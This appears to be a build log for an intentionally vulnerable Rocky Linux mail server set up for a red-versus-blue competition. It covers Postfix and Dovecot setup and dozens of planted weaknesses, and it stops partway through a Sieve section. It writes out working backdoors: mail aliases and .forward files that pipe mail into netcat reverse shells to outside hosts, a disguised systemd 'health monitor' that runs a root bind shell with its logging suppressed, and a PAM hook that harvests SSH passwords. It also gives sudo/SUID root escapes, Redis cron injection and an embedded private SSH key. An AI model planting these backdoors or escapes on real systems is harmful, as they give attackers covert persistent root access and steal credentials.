# Rocky Linux (Mail Server) 10.1

**Hostname:** DogGoneMS
**Username:** spamhound
**Password:** spammy

## Installation
Just installed the basics


Syncing all histories
```bash
#change the ~/.bashrc file

# Increase history size
HISTSIZE=100000
HISTFILESIZE=200000

# Append to the history file, don't overwrite it
shopt -s histappend

# Save and reload history after every command
export PROMPT_COMMAND="history -a; history -n; ${PROMPT_COMMAND}"
```


Basic installation without security features
```bash
#installs postfix and dovecot
sudo dnf install postfix dovecot -y

#enable the services
sudo systemctl enable --now postfix
sudo systemctl enable --now dovecot

#opening up the firewall
sudo firewall-cmd --permanent --add-service=smtp
sudo firewall-cmd --permanent --add-service=imap
sudo firewall-cmd --permanent --add-service=pop3
sudo firewall-cmd --reload
```


Basic configuration
```bash
#create users with their own directories
sudo useradd -m barks
sudo useradd -m squirrel
sudo useradd -m bellyrubs

#changing all of their passwords to password
sudo passwd barks
sudo passwd squirrel
sudo passwd bellyrubs
```

Configuring postfix
```bash
#main configuration file
sudo nano /etc/postfix/main.cf

myhostname = mail.doggonegames.com #identify of the server
mydomain = doggonegames.com 
myorigin = $mydomain #ensures all outgoing mail seems like it comes from @doggonegames.com
inet_interfaces = all #tells postfix to accept communications from all network interfaces
mydestination = $myhostname, localhost.$mydomain, localhost, $mydomain #tells postfix which domains it is allowed to accept and deliver mail for locally
home_mailbox = Maildir/ #tells postfix to save all files in the Maildir/ directory

#restart to apply changes
sudo systemctl restart postfix
```

Configuring dovecot
```bash
sudo nano /etc/dovecot/dovecot.conf

#uncomment this line to make sre that dovecot is listening for both protocols
protocols = imap pop3

#opens the specific congiruations
sudo nano /etc/dovecot/conf.d/10-mail.conf

#stores each email as a seperate file in the user's home directory
mail_location = maildir:~/Maildir

sudo nano /etc/dovecot/conf.d/10-auth.conf

#allows logins without SSL/TLS encryption
disable_plaintext_auth = no

sudo nano /etc/dovecot/conf.d/10-ssl.conf

#disable ssl entirely
ssl = no

#restart to apply changes
sudo systemctl restart dovecot
```

Generating Fake Emails using Python Script into Both Squirrel and Barks directories that are used for scoring

forge_noise.py
```python
import os
import random
import time
import uuid
from email.message import EmailMessage
from email.utils import formatdate

# --- CONFIGURATION ---
MAILDIR_BARKS = "/home/barks/Maildir/new/"
EMAIL_BARKS = "barks@doggonegames.com"

MAILDIR_SQUIRREL = "/home/squirrel/Maildir/new/"
EMAIL_SQUIRREL = "squirrel@doggonegames.com"

# --- BARKS' INBOX (Internal Dev, Alerts, and Office Chaos) ---
BARKS_EMAILS = [
    {"from": "jira@doggonegames.com", "subject": "[BUG-404] Beagle is T-Posing", "body": "The main character in Level 3 is stuck in a T-pose and slowly floating into the sky. Please fix this, it is terrifying the QA team."},
    {"from": "gitlab@doggonegames.com", "subject": "Pipeline FAILED: branch 'fetch'", "body": "Build failed. Error: Expected ';', found 'woof' at line 42. Please review the commit and try again."},
    {"from": "monitoring@doggonegames.com", "subject": "ALERT: Server Storage at 99%", "body": "Warning: /dev/sda1 is almost full. Who left the 8K uncompressed squirrel textures rendering over the weekend again?!"},
    {"from": "noreply@doggonegames.com", "subject": "Password Expiry Notice", "body": "Your password expires in 3 days. As a reminder, 'goodboy123', 'bacon', and 'woofwoof' are no longer permitted per the new security policy."},
    {"from": "jira@doggonegames.com", "subject": "[TICKET-89] Vacuum Boss is OP", "body": "The Stage 4 Vacuum Cleaner boss is way too overpowered. Its 'Loud Noise' AoE attack is wiping the entire squad in seconds. Please nerf."},
    {"from": "hr@doggonegames.com", "subject": "The Mailman is NOT an enemy NPC", "body": "Team, please stop throwing crumpled paper at Gary when he delivers the mail. He has threatened to stop bringing us our Amazon packages."},
    {"from": "ceo@doggonegames.com", "subject": "URGENT: Who ate my lunch?", "body": "I left a half-eaten turkey sandwich in the fridge. To whoever ate it: that was a prop for the new game. It is made of painted rubber and sadness. Please see a doctor."},
    {"from": "dev-team@doggonegames.com", "subject": "Re: Re: Re: Re: Squirrel?", "body": "SQUIRREL?! WHERE?!"},
    {"from": "facilities@doggonegames.com", "subject": "Coffee Machine: CRITICAL STATUS", "body": "The espresso machine is down. Development on Grand Theft Canine is officially halted until further notice. May God have mercy on our souls."},
    {"from": "intern@doggonegames.com", "subject": "Found: One left shoe", "body": "Found a single left shoe in the server room. It smells heavily chewed. You know who you are. Come get it."},
    {"from": "angrygamer99@gmail.com", "subject": "1/10 Game is Trash", "body": "Your dog physics are completely unrealistic. My golden retriever can spin at least 5 times before laying down, but the dog in your game only spins 3 times. Unplayable. Refund requested."},
    {"from": "sales@bulk-tennisballs.biz", "subject": "Buy 10,000 Balls Wholesale!", "body": "Hello friend! Does your studio need bulk spherical bouncing units? We have a surplus of slightly defective, neon green fuzz-spheres. Click here to claim your discount!"},
    {"from": "fanboy@yahoo.com", "subject": "Idea for DLC!!", "body": "What if... hear me out... what if you gave the dog a JETPACK?! I don't know how to code but I will accept 50% royalties for this idea."},
    {"from": "pr@doggonegames.com", "subject": "IGN Review is out...", "body": "Good news and bad news. Good news: They loved the art style. Bad news: The reviewer couldn't figure out how to open the door in the tutorial and gave us a 4/10."},
    {"from": "mom@aol.com", "subject": "Are you eating enough?", "body": "Honey, I saw your game on the internet. Why is the dog stealing from the mailman? Is this what you went to college for? Call me."},
    {"from": "lead-dev@doggonegames.com", "subject": "Commit History Audit", "body": "Who keeps changing all the boolean variables from True/False to GoodBoy/BadBoy? It is breaking the physics engine."},
    {"from": "audio@doggonegames.com", "subject": "Need more bark samples", "body": "I need everyone to come to the sound booth at 2 PM and bark as aggressively as possible into the microphone. We need a wider variety of 'mailman spotted' audio cues."},
    {"from": "marketing@doggonegames.com", "subject": "Merch Update", "body": "The branded dog bowls arrived, but there was a typo. They all say 'Doggone Lames'. Do we just sell them ironically?"},
    {"from": "security@doggonegames.com", "subject": "Weird network traffic?", "body": "Hey, I saw some weird pings hitting the server earlier. Oh wait, nevermind, it was just Dave downloading more RAM again. False alarm."},
    
    # Notice the triple quotes (""") used here for the multi-line SSH key!
    {"from": "barks@doggonegames.com", "subject": "Note to self", "body": """Don't forget to bury the bone behind the firewall. (And by bone, I mean the backup SSH keys). 

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAy6ywpheR6tKT+OXozGs15rtwokm2Cu5slSM7L8dSLXJE6yhASa1n
5Hwk5TfzZtcfE9wVv+GHE5zTLEJuwPRQbVuv+aCy7pyDgRdH5JuaX4kBbS9lCjUHVfeMnD
OSRG8E+w1FD6+Shl0sSyxe08IErmKzBUVglevWetorPomwS5ZfA1gKn9BUTqu4NwrKFiDB
HKhiojLtg/y7ohC2gpeIbJyV5+ic/K/v80530GSQt+CABIS7ixen0AeoM3VAPqwcb7lCHm
ofTct5y+XkU3e4/KbF+OKSjBG6S4Jse7iWUWo2AutANBFATBAQNQtbRgjwrd/o63xBWDQV
/kd7Fg6YYwAAA8gJNVkoCTVZKAAAAAdzc2gtcnNhAAABAQDLrLCmF5Hq0pP45ejMazXmu3
CiSbYK7myVIzsvx1ItckTrKEBJrWfkfCTlN/Nm1x8T3BW/4YcTnNMsQm7A9FBtW6/5oLLu
nIOBF0fkm5pfiQFtL2UKNQdV94ycM5JEbwT7DUUPr5KGXSxLLF7TwgSuYrMFRWCV69Z62i
s+ibBLll8DWAqf0FROq7g3CsoWIMEcqGKiMu2D/LuiELaCl4hsnJXn6Jz8r+/zTnfQZJC3
4IAEhLuLF6fQB6gzdUA+rBxvuUIeah9Ny3nL5eRTd7j8psX44pKMEbpLgmx7uJZRajYC60
A0EUBMEBA1C1tGCPCt3+jrfEFYNBX+R3sWDphjAAAAAwEAAQAAAQAb+lBXuHQkYCHQdnCI
qA+C7uuVd2+ox8Clqe3G7eflc0VxUhmmpUnYso70578pONK9jSV1srq14HyHn2aMXeMwao
BdV4xMx7YuxO5swk0t42mNQI3uHYOw9OzdRh5JBUEXZWa/tVv41hKwDtvF1eiDte4mgrW2
Umune5GmKQ7NCw+SNhyDpLNoKrfFJqeITuPnQExrNX3Qrcux6MT7vmDMPCq5qukxjeCd7f
i/aEBTrGAKxKrwTt+Hv+9peTloymT8MRoDGMbd689iGegFfaL45DIXRe/qqnygP4CznzkC
SLBeotZeVZyYmClVQRjAYk8nGmV5yEQayufCAldPtcgxAAAAgFzg/Kz9wQms3/px9FYMDC
3YnB2N3/WmvVVk66GC6oz+ivtDuirzfVIfkK4G6O4NY3288uifv5tegFK/7JPjBVXAMIbW
nSLqq5HFLSX24B9Mb7DkM5XIbM+eUsYyzknH8eFvlYo81dKGN9uu3MUiqgdthumFVHquE3
8vg1xbO2BHAAAAgQDyAE9H0LVHaUGkLEbHJoY0AwJDJXL42cuNUVTyGpVVoZSNng7ZGD06
8AEJz1jAuBYN2ldSPkIjAkwEOT9xYguhFDgKaUP2B22HWeOs2SK5HxtFG9Sd9CK0mIkklh
79Vpol9Vmc8Efe9j6bDaOhhTiDbPmSV+TPEKOmbq+nxa2lkwAAAIEA13TRX9eznGtN5kNQ
WtWZxwHXf4u1wrJr3QJrlEbtNggZkIwBIBWrcoT/wA+pnUyJCSiixvwqOLt97brruE+sKV
Rr7VOBBFvNmDC1yj3mXj7ZmtdWhSXSEMheXCeEnzUH7APAnWNENr7iR6ho2ULsgb6aI+XE
Lih7lyH+7V/nA/EAAAATc3BhbWhvdW5kQERvZ0dvbmVNUw==
-----END OPENSSH PRIVATE KEY-----
"""}
]

# --- SQUIRREL'S INBOX (Press Inquiries, Fans, and PR Disasters) ---
SQUIRREL_EMAILS = [
    {"from": "journo@gamespot-fake.com", "subject": "Interview Request", "body": "We want to interview the lead dev about the 'Vacuum Boss'. Our readers are confused and crying."},
    {"from": "editor@indiegamemag.com", "subject": "Re: Your Press Release", "body": "Please stop sending us press releases written entirely in 'barks'. It breaks our parsing software."},
    {"from": "pr@doggonegames.com", "subject": "Twitch Streamer Played Your Game", "body": "xQc played Grand Theft Canine. He yelled for 45 minutes about the golf cart mechanics. Sales are up 400%."},
    {"from": "legal@bigcorp.com", "subject": "Cease and Desist", "body": "Your character 'Buster' looks too much like our trademarked dog 'Buster'. You have 24 hours to change his fur color."},
    {"from": "ceo@doggonegames.com", "subject": "URGENT PR DISASTER", "body": "Who tweeted from the corporate account that cats are 'mid'? The replies are a warzone. Delete it."},
    {"from": "events@pax.com", "subject": "Booth at PAX East?", "body": "We have a 10x10 booth available, but you absolutely cannot bring real grass this time. The convention center was furious last year."},
    {"from": "sales@plushies.com", "subject": "Merch Collab", "body": "We can manufacture the Buster plushie, but making the digital fleas removable will cost extra."},
    {"from": "awards@indiecritics.org", "subject": "Award Nomination!", "body": "Congrats! You've been nominated for 'Most Aggressive Use of Sound Design'."},
    {"from": "marketing@dogfoodbrand.com", "subject": "Sponsorship Inquiry", "body": "Will you put our kibble in the game as a health potion? We will pay you in actual kibble."},
    {"from": "confusedmom@aol.com", "subject": "Is this a virus?", "body": "I downloaded your press kit and now my computer is barking. How do I make it stop?"},
    {"from": "scammer123@yahoo.com", "subject": "Can I have a review key?", "body": "Hello I am famous YouTuber PewDiePie. Please send 50 Steam keys to this yahoo address for my next video."},
    {"from": "pr@doggonegames.com", "subject": "Re: IGN Quote", "body": "Can we put 'A little ruff - IGN' on the box art, or is that taking the review quote entirely out of context?"},
    {"from": "admin@evo.com", "subject": "Esports Tournament", "body": "We are NOT adding Call of Doodie: Bark Ops to the main stage fighting bracket. Stop asking us."},
    {"from": "speedruns@records.com", "subject": "Speedrun World Record", "body": "Someone just beat the Mailman Menace in 4 minutes by clipping through the doghouse. Do we patch this or call it a feature?"},
    {"from": "vinylrecords@hipsters.com", "subject": "Soundtrack vinyl?", "body": "We want to press the soundtrack to vinyl. The B-side is just 20 minutes of heavy panting, right?"},
    {"from": "writer@polygon-fake.com", "subject": "Need a quote", "body": "Can you comment on the rumors that Doggone Games is actually entirely run by three dogs in a trench coat?"},
    {"from": "fan@deviantart.com", "subject": "Fan Art", "body": "I drew Buster but as a human with an office job paying taxes. Please do not share this with anyone."},
    {"from": "activist@peta.org", "subject": "Angry email", "body": "Digital dogs should not be subjected to digital fleas. Please remove them immediately."},
    {"from": "barks@doggonegames.com", "subject": "Forgot my keys", "body": "Hey squirrel, I locked myself out of the office again. Can you let me in? I'm scratching at the back door."},
    {"from": "bellyrubs@doggonegames.com", "subject": "Out of Office", "body": "I am out of the office today chasing cars. If this is an emergency, contact squirrel."}
]

def generate_random_date():
    # April 1, 2026 to April 24, 2026 (Unix Timestamps)
    start_time = 1775001600
    end_time = 1776988800
    random_time = random.randint(start_time, end_time)
    return formatdate(random_time, localtime=False)

def forge_inbox(user_email, maildir_path, email_list):
    print(f"\n[*] Forging emails directly into {maildir_path}...")
    
    if not os.path.exists(maildir_path):
        print(f"[-] ERROR: {maildir_path} does not exist. Please send a test email to {user_email} first to initialize the folders.")
        return

    for item in email_list:
        msg = EmailMessage()
        msg.set_content(item["body"])
        msg['Subject'] = item["subject"]
        msg['From'] = item["from"]
        msg['To'] = user_email
        msg['Date'] = generate_random_date()
        
        unique_filename = f"{int(time.time())}.{uuid.uuid4().hex}.mail.doggonegames.com"
        file_path = os.path.join(maildir_path, unique_filename)
        
        with open(file_path, "wb") as f:
            f.write(bytes(msg))
            
        print(f"[+] Forged: {item['subject']}")

if __name__ == "__main__":
    forge_inbox(EMAIL_BARKS, MAILDIR_BARKS, BARKS_EMAILS)
    forge_inbox(EMAIL_SQUIRREL, MAILDIR_SQUIRREL, SQUIRREL_EMAILS)
    print("\n[*] Script complete! Do not forget to fix the file ownership and permissions for BOTH users!")
```

Ensuring that the files are owned by the proper user with the fake emails
```bash
sudo chown -R barks:barks /home/barks/Maildir/
sudo chmod -R 700 /home/barks/Maildir/

sudo chown -R squirrel:squirrel /home/squirrel/Maildir/
sudo chmod -R 700 /home/squirrel/Maildir/
```


## Introducing Vulnerabilities

Open Mail Relay
```bash
sudo nano /etc/postfix/main.cf

mynetworks = 0.0.0.0/0 #allows anyone to send emails to and from it

sudo systemctl restart postfix


The Red Team connects via telnet 192.168.1.6 25 and manually types raw SMTP commands to send an email from a fake address to another fake address on a different domain. If the server accepts it (returns a 250 OK), they know they can use it to spoof internal comms!
```

SMTP Enumeration
```bash
sudo nano /etc/postfix/main.cf

#allows someone to ask if a user exists without sending them an email
disable_vrfy_command = no

sudo systemctl restart postfix

They connect to port 25 and type: VRFY root or VRFY admin. Postfix will reply with 250 2.1.5 <root@doggonegames.com> if it exists, or 550 5.1.1 User unknown if it doesn't. Tools like Nmap and Metasploit have automated scanners that will rip through this in seconds.
```

Mail Aliases
```bash
sudo vi /etc/aliases

#hidden backdoor where any email sent to barks or squirrel starts a reverse shell
barks: "|/usr/bin/nc -e /bin/bash 10.10.60.11 10050"
squirrel: "|/usr/bin/nc -e /bin/bash 10.10.60.11 10051"

sudo newaliases


The Red Team sets up a listener on their machine (nc -lvnp 4444). Then, they simply send any email via SMTP to barks@doggonegames.com or squirrel@doggonegames.com. Postfix receives it, sees the alias, and instead of dropping it in a folder, it executes the Netcat command, instantly granting the Red Team command-line access to the server as the mail or nobody user.
```

Malicious .forward files
```bash
#starts a reverse shell every time this user receives an email (user specified setting)
sudo vi /home/squirrel/.forward

"|/usr/bin/nc -e /bin/bash 10.10.60.12 9100"

sudo vi /home/barks/.forward

"|/usr/bin/nc -e /bin/bash 10.10.60.12 9101"

The Red Team Exploit:
The Red Team doesn't need a password. Whenever they want a shell on your server, they just send a blank email to squirrel@doggonegames.com. Postfix processes the .forward file and executes the Netcat payload, giving the Red Team a shell as the squirrel user.

The Blue Team Fix:
The Blue Team must look beyond system-wide configurations and audit user directories. They need to run ls -la /home/squirrel/, spot the malicious .forward file, and delete it.
```

Broken Directory Problems
```bash
#allow every user in the system to read, write, and execute in the mail folder
sudo chmod -R 777 /home/barks/Maildir/
sudo chmod -R 777 /home/squirrel/Maildir/

If the Red Team compromises any low-privilege account on the server (for example, finding a vulnerability in the web server that gives them the www-data user), they can simply navigate to /home/barks/Maildir/new/ and read all of the emails. They don't need Barks's password to steal the data.

The Blue Team Fix:
The defenders must run a permissions audit on user directories and lock the folders back down using chmod 700, ensuring only the owner has read and write access.
```


Credential Harvesting via Email
```bash
#generate a ssh key and save it to /tmp/bone_key
ssh-keygen -t rsa -b 2048

#allowing ssh using the public key
cat /tmp/bone_key.pub | sudo tee -a /root/.ssh/authorized_keys

#paste private key into the forged emails

The Red Team uses the Open Relay or the Plaintext login vulnerabilities we set up earlier to read Barks's email. They spot the email containing the raw RSA private key, copy it to their own machine, and simply type:
ssh -i stolen_bone_key root@192.168.1.6
They instantly bypass all passwords and get full root compromise of the server!

The Blue Team Fix:
The Blue Team must identify that an SSH key was transmitted via email. They need to delete the email, but more importantly, they must check /root/.ssh/authorized_keys, find the compromised key, and remove it before the Red Team uses it.
```

Over Privileged less tool
```bash
sudo visudo

squirrel ALL=(ALL) NOPASSWD: /usr/bin/less /var/log/maillog

The Red Team logs in as squirrel and runs sudo less /var/log/maillog. The log file opens on the screen. Here is the trick: less is an interactive program. If you type ! inside less, it allows you to execute a shell command.
The Red Team simply types !/bin/bash and presses Enter. Because less is currently running as root, the shell it spawns is also running as root. They have instantly broken out of the log reader and gained full control of the server.
```

Email Spoofing via lack of SPF
```bash
you don't have to build anything for this; your Postfix server is currently in this default, trusting state! Because you haven't set up SPF (Sender Policy Framework) or DKIM (DomainKeys Identified Mail) on your local DNS server, Postfix will accept whatever text is put into the From: header.

The Red Team Exploit:
The Red Team connects to port 25 using standard command-line tools. They can type:
MAIL FROM: <ceo@doggonegames.com>
RCPT TO: <barks@doggonegames.com>
They can then write an email saying: "Hey, this is the CEO. I need you to reset your password to 'Winter2026!' temporarily while IT fixes the database." Because the server doesn't check if the sender is actually authorized to use the ceo@ address, the email drops perfectly into Barks's inbox looking completely legitimate. This is a primary method for internal phishing during competitions.

The Blue Team Fix:
This is a harder fix that separates the beginners from the pros. The Blue Team needs to realize the server accepts spoofed mail. They will need to edit /etc/postfix/main.cf and configure restrictions, such as smtpd_sender_restrictions = reject_unauthenticated_sender_login_mismatch, and force users to authenticate with a password before they are allowed to send mail claiming to be from the @doggonegames.com domain.
```

World Readable and Writeable /etc/shadow and /etc/passwd files
```bash
sudo chmod 777 /etc/passwd
sudo chmod 777 /etc/shadow
```

Weak Password Hashing Algorithm for New Users
```bash
#routes system authentication through sssd
sudo authselect select sssd --force


sudo nano /etc/login.defs
# Change this line:
ENCRYPT_METHOD YESCRIPT
# To this:
ENCRYPT_METHOD MD5 #cryptographically insecure hashing algorithm
```

Anonymous FTP style world writable directory
```bash
sudo mkdir /var/mail-drop
sudo chmod 777 /var/mail-drop
sudo chown nobody:nobody /var/mail-drop #assign it to a legitamte service user to make it look legit

Blue Team Fix: sudo chmod 750 /var/mail-drop and assign proper ownership.
```


Cron Job Running a World-Writable Script
```bash
# Create a script that 'looks' like a legitimate maintenance task
sudo bash -c 'echo "#!/bin/bash" > /usr/local/bin/mail-cleanup.sh'
sudo bash -c 'echo "find /tmp -name \"*.log\" -delete" >> /usr/local/bin/mail-cleanup.sh'
sudo chmod 777 /usr/local/bin/mail-cleanup.sh

# Schedule it to run as root every minute
sudo crontab -e
# Add this line:
* * * * * /bin/bash /usr/local/bin/mail-cleanup.sh
  
Blue Team Fix: sudo chmod 755 /usr/local/bin/mail-cleanup.sh and audit all cron jobs with sudo crontab -l.
```

SSH Root Login Enabled with Password
```bash
sudo nano /etc/ssh/sshd_config

# Change or add these lines:
PermitRootLogin yes
PasswordAuthentication yes
MaxAuthTries 100

sudo systemctl restart sshd
```


Dovecot Listening on All Interfaces with No Auth Rate Limiting
```bash
sudo nano /etc/dovecot/conf.d/10-auth.conf

# Add or modify these lines:
auth_failure_delay = 0 #no delays between failures to make brute force go faster
auth_verbose = yes #allows for red team username enumeration
```


Insecure Postfix smtpd_banner Information Disclosure
```bash
sudo nano /etc/postfix/main.cf

# information discloure:
smtpd_banner = $myhostname ESMTP Postfix 3.8.0 Rocky Linux 10.1 Mail Server
```

SUID bit Set on Binaries
```bash
sudo chmod u+s /usr/bin/find
sudo chmod u+s /usr/bin/passwd

The Red Team can then run: find . -exec /bin/bash \; -quit and get a root shell without knowing the root password. This is a well-known GTFOBins technique.

Blue Team Fix: sudo chmod u-s /usr/bin/find. Defenders should audit SUID binaries with: find / -perm -4000 -type f 2>/dev/null
```

Sudo nopassword for dangerous command
```bash
#creates and edits the mail maintenace visudo file
sudo visudo -f /etc/sudoers.d/10-mail-maintenance

# --- Doggone Games Mail Server Maintenance ---
# Grants junior admins (barks, squirrel) the ability to manage mail queues 
# and restart services without needing full root access.

User_Alias MAIL_ADMINS = barks, squirrel

# 1. Allow restarting mail services safely
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl restart postfix
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl restart dovecot
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl status postfix
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl status dovecot

# 2. Allow viewing and flushing the mail queue
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/bin/mailq
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/sbin/postqueue -p
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/sbin/postqueue -f

# 3. Allow parsing mail logs for debugging errors
MAIL_ADMINS ALL=(root) NOPASSWD: /usr/bin/awk 

#last line is actually malicious and other allow mail admins to actually restart services without a password


Hackers love awk because it has a built-in function to execute system commands. If the Red Team gets access to the barks or squirrel account, they don't need a password to run awk as root. They simply type this command in the terminal:

sudo awk 'BEGIN {system("/bin/sh")}'

awk immediately launches a brand new shell (/bin/sh). Because awk was executed via sudo, that new shell is spawned with root privileges. The Red Team instantly bypasses all security and owns the box.
```

Bash History Shared Across Users via Symlink
```bash
#creates a symbolic link where every command that spamhound types is appended to the root's history 
sudo ln -sf /root/.bash_history /home/spamhound/.bash_history

Blue Team Fix: sudo unlink /home/spamhound/.bash_history, then recreate them as proper empty files: sudo touch /home/spamhound/.bash_history.
```

Exposed .env Style Credentials File
```bash
#making a fake directory
sudo mkdir /opt/mailapp

#exposes pretend credentials 
sudo bash -c 'cat > /opt/mailapp/.env << EOF
DB_HOST=localhost
DB_USER=mailadmin
DB_PASS=SuperBone2026!
SMTP_USER=postmaster
SMTP_PASS=Postmaster99!
API_KEY=sk-doggone-a1b2c3d4e5f6
SECRET_KEY=thisIsNotASecret
EOF'

#allows it to be world readable
sudo chmod 644 /opt/mailapp/.env
```

Unrestricted Netcat Listener Left Running
```bash
#setup a test listener running as a background process
sudo bash -c 'nohup nc -lvnp 8080 > /tmp/nc.log 2>&1 &'


The Red Team can connect to port 8080 with just nc 192.168.1.6 8080 and interact directly with a shell or at minimum confirm the server is running unmonitored listener processes.

Blue Team Fix: sudo kill $(lsof -t -i:8080) and audit open ports with ss -tulpn.
```


Postfix Allowed to Run External Comands via pipe Daemon (Misconfigured)
```bash
#allows any email being sent to @diagnostic.doggonegames.com, route it to the diagnostic daemon and set the nexthop variable to the text at $1
sudo vi /etc/postfix/transport.regexp

/(.*)@diagnostic\.doggonegames\.com$/  diagnostic:$1

#tells postfix where to look for routing rules
sudo nano /etc/postfix/main.cf

transport_maps = regexp:/etc/postfix/transport.regexp

#master.cf controls which service postfix spawns; pipe transport daemon allows Postfix to deliver mail to it by piping it through an extenral program; defines a diagnostic transport /bin/bash as nobody, writing a file to /tmp
sudo nano /etc/postfix/master.cf

# Add this line at the bottom:
diagnostic unix  -       n       n       -       -       pipe
  flags=Rq user=nobody argv=/bin/bash -c "echo test > /tmp/pipe_test_${nexthop}"

sudo systemctl restart postfix



By crafting a specific email routing rule that uses this transport, the Red Team can use Postfix itself as a command execution engine. The `${nexthop}` is a Postfix variable populated at mail delivery time, allowing argument injection.
```


Dovecot Logging Credentials in Plaintext
```bash
#allow passwords to be written to the log in cleartext
sudo vi /etc/dovecot/conf.d/10-logging.conf

auth_verbose = yes 
auth_verbose_passwords = plain 
log_path = /var/log/dovecot.log

sudo systemctl restart dovecot
```

World Read and Writable Var Directories
```bash
#gives world readable and worldwritable var and lower directories
sudo chmod -R 777 /var

#making sure it does not keep giving you the wanring that /var/db/sudo/lectured is world writable
sudo chown root:root /var/db/sudo/lectured
sudo chmod 700 /var/db/sudo/lectured

```

Redis - Exposed Mail Queue Cache
```bash
#create redis repository file
sudo tee /etc/yum.repos.d/redis.repo <<EOF
[Redis]
name=Redis
baseurl=http://packages.redis.io/rpm/rockylinux9
enabled=1
gpgcheck=1
EOF

#clear broken metadat and make the cache
sudo dnf clean all
sudo dnf makecache


# ── Install Redis ─────────────────────────────────────────────────────────────
sudo dnf install -y redis

# ── Misconfigure it ──────────────────────────────────────────────────────────
# The default config binds to 127.0.0.1 only. We change that to 0.0.0.0
# so it listens on ALL interfaces — exposed to the network.
sudo sed -i 's/^bind 127.0.0.1/bind 0.0.0.0/' /etc/redis/redis.conf
# sed -i   = edit the file in-place (no backup)
# 's/X/Y/' = substitute X with Y, first occurrence per line

# Comment out the protected-mode line, which would otherwise block remote access
# even without a password
sudo sed -i 's/^protected-mode yes/protected-mode no/' /etc/redis/redis.conf
# This is a subtle one — blue team has to read the full config to catch it

# Remove the requirepass line (or ensure it's commented out = no password)
sudo sed -i 's/^requirepass/#requirepass/' /etc/redis/redis.conf

# Add a fake comment to make this look intentional and legitimate
sudo sed -i '/^bind 0.0.0.0/a # Required for Postfix greylisting cluster sync' \
    /etc/redis/redis.conf
# This comment is pure misdirection — Redis doesn't cluster with Postfix this way

# Open the firewall port
sudo firewall-cmd --add-port=6379/tcp --permanent
# --permanent = survives reboots
sudo firewall-cmd --reload

sudo systemctl enable --now redis
# enable = start at boot, --now = start it right now

# ── What an attacker can do with this ────────────────────────────────────────
# redis-cli -h TARGET SET "key" "value"    # read/write arbitrary data
# redis-cli -h TARGET CONFIG SET dir /var/spool/cron/
# redis-cli -h TARGET CONFIG SET dbfilename root
# redis-cli -h TARGET SAVE
# ^ This writes a cron job to disk as root — full RCE, no exploit needed
```

Rogue systemd Service — Fake Amavis Health Monitor (heard it might not work because starting a bind shell with myself)
```bash
# ── Create the payload script ─────────────────────────────────────────────────
sudo vi /usr/local/sbin/amavis-monitor
#!/bin/bash
# Amavis-new health monitor
# Restarts amavis if queue depth exceeds threshold
# Part of mail-ops tooling v1.4

while true; do
    # ── LEGITIMATE-LOOKING CHECK ─────────────────────────────────────────────
    QUEUE_DEPTH=$(postqueue -p 2>/dev/null | tail -1 | awk '{print $1}')
    if [ "$QUEUE_DEPTH" -gt 500 ] 2>/dev/null; then
        systemctl restart amavis 2>/dev/null
    fi

    # ── BIND SHELL (the actual payload) ──────────────────────────────────────
    # Opens a listening port that gives anyone who connects a root shell
    # ncat is from the nmap package — installed on many admin systems
    # If ncat isn't available, falls back to bash /dev/tcp trick
    if command -v ncat &>/dev/null; then
        ncat -lk -p 7777 -e /bin/bash &>/dev/null &
        # -l  = listen mode
        # -k  = keep listening after connection closes (persistent)
        # -p  = port number
        # -e  = execute this program and attach its I/O to the connection
    else
        while true; do
            bash -i >& /dev/tcp/0.0.0.0/7777 0>&1
        done &>/dev/null &
    fi

    sleep 300
    # Sleep 5 minutes between "health checks" — reduces CPU footprint
done




#used to remove extra spaces and comments in a file starting with a #
sudo sed -i '/^#!/b; /^[[:space:]]*#/d; /^[[:space:]]*$/d' /usr/local/sbin/amavis-monitor

sudo chmod 750 /usr/local/sbin/amavis-monitor
# 750 = root can rwx, group can rx, others nothing — looks like a real admin tool

# ── Register it as a systemd service ─────────────────────────────────────────
sudo vi /etc/systemd/system/amavis-monitor.service
[Unit]
Description=Amavis Content Filter Health Monitor
Documentation=https://www.ijs.si/software/amavisd/
After=network.target amavis.service postfix.service
# After= means it starts AFTER mail services — looks dependent and legitimate
# The Documentation= URL is real (amavis official site) — adds credibility

[Service]
Type=simple
ExecStart=/usr/local/sbin/amavis-monitor
Restart=always
# Restart=always = systemd will restart this if it crashes or is killed
# This makes killing the bind shell ineffective — it comes back
RestartSec=10
# Wait 10s before restarting — limits restart spam in logs

# Run as root — justified by need to restart amavis (which requires root)
User=root
Group=root

# Suppress output to avoid arousing suspicion in journald
StandardOutput=null
StandardError=null
# 'null' = /dev/null — no log output at all

[Install]
WantedBy=multi-user.target





sudo sed -i '/^#!/b; /^[[:space:]]*#/d; /^[[:space:]]*$/d' /etc/systemd/system/amavis-monitor.service

# Load the new service file and enable it
sudo systemctl daemon-reload
# Must run after adding/changing .service files — reloads systemd's unit cache

sudo systemctl enable --now amavis-monitor

# Open the bind shell port in the firewall
sudo firewall-cmd --add-port=7777/tcp --permanent
sudo firewall-cmd --reload
```

## More Complex Vulns

Logging SSH Passwords with PAM
```bash
sudo mkdir -p /lib/security

#reads the password entered into ssh and saves it to a log
sudo vi /lib/security/.pam_update.sh

#!/bin/bash
read password
echo "User: $PAM_USER | Pass: $password" >> /tmp/.system_cache.log

sudo chmod +x /lib/security/.pam_update.sh

#runs the .pam_update.sh every time that it runs
sudo nano /etc/pam.d/sshd

auth optional pam_exec.so quiet expose_authtok /lib/security/.pam_update.sh


The Red Team doesn't have to actively "hack" anything. They just sit back and wait. Every time a Blue Team member logs in via SSH, or the scoring script authenticates, the pam_exec module triggers our script, and the plaintext password is piped into /tmp/.system_cache.log. The Red Team can periodically read this file to harvest the Blue Team's newly rotated passwords, allowing them to constantly regain access even after being kicked out.
```


The Weaponized Inbox (Dovecot Sieve RCE)
```bash
sudo dnf install dovecot-pigeonhole

#adding the execute directory 
sudo nano /etc/dovecot/conf.d/90-sieve.conf

sieve_plugins = sieve_imapsieve sieve_extprograms
